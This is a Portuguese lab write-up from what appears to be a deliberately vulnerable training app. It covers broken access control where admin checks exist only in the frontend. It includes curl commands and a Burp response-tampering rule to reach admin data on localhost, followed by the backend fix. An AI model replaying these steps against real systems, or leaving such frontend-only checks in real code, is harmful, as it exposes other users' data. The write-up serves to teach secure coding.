# 3 — Validação de admin só no front

**Branches:** `3-admin-no-front` · `3-admin-no-front-correcao`

## Problema
A tela de admin é escondida no front por um `if (user.role === 'admin')`, e esse `role`
vem do **JSON da resposta** de login (`/api/auth/login`) ou de `/api/auth/me`. Mas o
**backend não valida** se quem chama `/api/admin/*` é admin — só exige estar logado.
Resultado: quem muda o `role` na resposta (ex.: com o Burp) liga o menu, e o back entrega
os dados de todos.

## Como explorar
```bash
git checkout 3-admin-no-front
npm run dev
```
**1) Direto na API** (Burp/curl) — logue como `ana@cliente.dev` e pegue o token:
```bash
TOKEN=$(curl -s localhost:3001/api/auth/login -H 'content-type: application/json' \
  -H 'X-Requested-With: VibeCRM' -c /tmp/j \
  -d '{"email":"ana@cliente.dev","senha":"Ana@2026!"}' | npx --yes node -e 'process.stdin.on("data",d=>console.log(JSON.parse(d).accessToken))')
curl -s localhost:3001/api/admin/metricas -H "authorization: Bearer $TOKEN"   # 200 com tudo!
```
**2) Pelo front (Burp Match & Replace)** — o front confia no `user.role` que chega
no corpo JSON. No Burp, em **Proxy > Match and Replace** (ou interceptando a resposta),
troque na resposta de `/api/auth/login` (e `/api/auth/me`):
```
"role":"user"   →   "role":"admin"
```
O front passa a renderizar o menu **"Painel admin"** e abre a tela. Como o backend não
valida admin nesta branch, as chamadas `/api/admin/*` respondem 200 com os dados.

> Não adianta mexer **dentro** do access token (JWT): ele é base64 + assinado (HS256),
> então alterar o payload invalida a assinatura. O vetor aqui é o **JSON** `user`, que o
> front usa direto, não o conteúdo do token.

## Correção (`3-admin-no-front-correcao`)
- Autorização no **backend**: `router.use(requireAuth, requireAdmin)`.
- O `role` vem do **banco**, nunca do cliente. Não-admin recebe **403**.
- Esconder no front é só UX; a decisão de acesso é sempre no servidor.
